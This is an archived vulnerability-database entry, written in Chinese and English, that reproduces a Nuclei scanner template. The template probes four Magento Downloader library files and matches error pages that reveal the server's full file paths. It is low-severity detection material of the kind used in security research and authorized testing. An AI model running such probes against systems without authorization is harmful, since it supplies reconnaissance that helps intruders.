---
title: 'magento-downloader-fpd: Magento Downloader - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: magento downloader fpd
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/magento/magento-downloader-fpd.yaml
biupoc_url: https://poc.biu.life/ti/eXMcYJdo8397XnxIXQgJhK0oKdCGxm0QyOgG06qDvY_LA67oJW2POGJmiEL8UbHrPHq18O1d0N83k_m3rnolzNkwl9tOX7LpYmq92Ow
references:
- https://s4e.io/tools/magento-downloader-full-path-disclosure-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/00e37e6c166cab34d55f534119f3ad66f509e9ed
- https://github.com/projectdiscovery/nuclei-templates
- https://magento.stackexchange.com/questions/16504/recommended-method-to-protect-downloader
---

# magento-downloader-fpd: Magento Downloader - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eXMcYJdo8397XnxIXQgJhK0oKdCGxm0QyOgG06qDvY_LA67oJW2POGJmiEL8UbHrPHq18O1d0N83k_m3rnolzNkwl9tOX7LpYmq92Ow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：magento downloader fpd
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected Magento Downloader component exposed internal file system paths through direct file access.

## PoC

```yaml
id: magento-downloader-fpd

info:
  name: Magento Downloader - Full Path Disclosure
  author: 0x_Akoko
  severity: low
  description: |
    Detected Magento Downloader component exposed internal file system paths through direct file access.
  reference:
    - https://magento.com
  classification:
    cwe-id: CWE-200
  metadata:
    max-request: 4
    verified: true
  tags: magento,fpd,exposure,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/downloader/lib/Mage/Backup/Nomedia.php"
      - "{{BaseURL}}/downloader/lib/Mage/Archive/Tar.php"
      - "{{BaseURL}}/downloader/lib/Mage/Archive/Gz.php"
      - "{{BaseURL}}/downloader/lib/Mage/Archive/Bz.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "not found", "downloader/lib/Mage/")'
          - 'contains_any(body, "Mage_Backup", "Mage_Archive")'
        condition: and
# digest: 4b0a00483046022100c0589deacc4e64e44adc0155c5dcf6e9a8c83ed8f839eb2199a77dc6d36c766302210083b2fc592880cf0a42193589302025cc6623be8f354153e0d53a2fc86581e588:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_magento-downloader-fpd-magento-downloader-full-path-disclosure.yaml`](../../pocs/2026/2026_magento-downloader-fpd-magento-downloader-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/magento/magento-downloader-fpd.yaml
- https://s4e.io/tools/magento-downloader-full-path-disclosure-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/00e37e6c166cab34d55f534119f3ad66f509e9ed
- https://github.com/projectdiscovery/nuclei-templates
- https://magento.stackexchange.com/questions/16504/recommended-method-to-protect-downloader
